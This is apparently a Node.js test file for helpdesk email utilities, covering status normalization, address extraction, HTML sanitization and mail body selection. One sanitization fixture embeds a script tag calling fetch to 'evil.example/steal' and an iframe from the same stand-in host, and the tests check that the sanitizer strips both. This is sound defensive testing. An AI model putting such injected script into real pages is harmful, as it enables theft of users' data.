import test from 'node:test';
import assert from 'node:assert/strict';
import {
  extractEmailAddress,
  htmlToReadableText,
  normalizeHelpdeskStatus,
  resolveMailBodyText,
} from '../utils/contract-helpers.ts';

test('normalizeHelpdeskStatus maps display names, hyphens, spaces, and aliases to canonical API keys', () => {
  assert.equal(normalizeHelpdeskStatus('Open'), 'open');
  assert.equal(normalizeHelpdeskStatus('In Progress'), 'in_progress');
  assert.equal(normalizeHelpdeskStatus('in-progress'), 'in_progress');
  assert.equal(normalizeHelpdeskStatus('IN   PROGRESS'), 'in_progress');
  assert.equal(normalizeHelpdeskStatus('inprogress'), 'in_progress');
  assert.equal(normalizeHelpdeskStatus('Working'), 'in_progress');
  assert.equal(normalizeHelpdeskStatus('Assigned'), 'in_progress');
  assert.equal(normalizeHelpdeskStatus('On Hold'), 'on_hold');
  assert.equal(normalizeHelpdeskStatus('on-hold'), 'on_hold');
  assert.equal(normalizeHelpdeskStatus('Awaiting Customer'), 'awaiting_customer');
  assert.equal(normalizeHelpdeskStatus('waiting on customer'), 'awaiting_customer');
  assert.equal(normalizeHelpdeskStatus('RESOLVED'), 'resolved');
  assert.equal(normalizeHelpdeskStatus('Done'), 'resolved');
  assert.equal(normalizeHelpdeskStatus('Completed'), 'resolved');
  assert.equal(normalizeHelpdeskStatus('Closed'), 'closed');
  assert.equal(normalizeHelpdeskStatus('Cancelled'), 'closed');
  assert.equal(normalizeHelpdeskStatus('   '), 'open');
  assert.equal(normalizeHelpdeskStatus(undefined), 'open');
});

test('extractEmailAddress handles RFC-5322 headers, quoted commas, unicode names, and invalid inputs', () => {
  assert.equal(extractEmailAddress('Priya Sharma <priya.sharma@acme.co.in>'), 'priya.sharma@acme.co.in');
  assert.equal(extractEmailAddress('"Payroll, India" <payroll+in@company.com>'), 'payroll+in@company.com');
  assert.equal(extractEmailAddress('José García <jose.garcia@corp.eu>'), 'jose.garcia@corp.eu');
  assert.equal(extractEmailAddress('<alerts@masterhrms.com>'), 'alerts@masterhrms.com');
  assert.equal(extractEmailAddress('  helpdesk@masterhrms.com  '), 'helpdesk@masterhrms.com');
  assert.equal(extractEmailAddress('Reply to hr@acme.com immediately'), 'hr@acme.com');
  assert.equal(extractEmailAddress('   '), '');
  assert.equal(extractEmailAddress(null), '');
  assert.equal(extractEmailAddress(12345), '');
});

test('htmlToReadableText sanitizes active/hidden tags, decodes entities, and preserves readable layout', () => {
  const unsafeHtml = `
    <!DOCTYPE html>
    <html>
      <head>
        <title>Hidden Title</title>
        <style>.x { display: none; }</style>
        <script>fetch("https://evil.example/steal")</script>
      </head>
      <body>
        <!-- secret tracking comment -->
        <noscript>Enable JS</noscript>
        <iframe src="https://evil.example/frame">frame content</iframe>
        <svg><text>svg-noise</text></svg>
        <object data="x.swf">obj</object>
        <p>Hi&nbsp;Team &amp; Lead,</p>
        <div>Invoice #104 &mdash; Amount: &#8377;42,500 (&quot;Settled&quot;)</div>
        <ul>
          <li>PF Credit: &#x20B9;3,600</li>
          <li>Note: Don&rsquo;t reply &lt;automated&gt;</li>
        </ul>
        <hr />
        <p>Regards,<br>Finance&hellip;</p>
      </body>
    </html>
  `;

  const out = htmlToReadableText(unsafeHtml);
  assert.equal(out.includes('evil.example'), false);
  assert.equal(out.includes('display: none'), false);
  assert.equal(out.includes('Hidden Title'), false);
  assert.equal(out.includes('secret tracking'), false);
  assert.equal(out.includes('Enable JS'), false);
  assert.equal(out.includes('frame content'), false);
  assert.equal(out.includes('svg-noise'), false);
  assert.equal(out.includes('Hi Team & Lead,'), true);
  assert.equal(out.includes('Invoice #104 — Amount: ₹42,500 ("Settled")'), true);
  assert.equal(out.includes('• PF Credit: ₹3,600'), true);
  assert.equal(out.includes("• Note: Don't reply <automated>"), true);
  assert.equal(out.includes('---'), true);
  assert.equal(out.includes('Regards,\nFinance…'), true);

  assert.equal(htmlToReadableText(''), '');
  assert.equal(htmlToReadableText(null), '');
});

test('resolveMailBodyText enforces text > bodyText > html > bodyHtml > snippet precedence', () => {
  assert.equal(
    resolveMailBodyText({
      text: '  Primary plain text  ',
      bodyText: 'Secondary plain',
      html: '<p>HTML</p>',
      snippet: 'Snippet',
    }),
    'Primary plain text'
  );
  assert.equal(
    resolveMailBodyText({
      text: '   ',
      bodyText: 'Secondary plain text',
      html: '<p>HTML</p>',
    }),
    'Secondary plain text'
  );
  assert.equal(
    resolveMailBodyText({
      text: '',
      bodyText: '',
      html: '<div><p>Line 1</p><p>Line 2</p></div>',
      bodyHtml: '<p>Body HTML</p>',
    }),
    'Line 1\nLine 2'
  );
  assert.equal(
    resolveMailBodyText({
      bodyHtml: '<script>x()</script><p>Safe bodyHtml</p>',
      snippet: 'Fallback snippet',
    }),
    'Safe bodyHtml'
  );
  assert.equal(
    resolveMailBodyText({
      html: '<script>onlyScript()</script>',
      snippet: '  Clean snippet  ',
    }),
    'Clean snippet'
  );
  assert.equal(resolveMailBodyText({}), '');
});
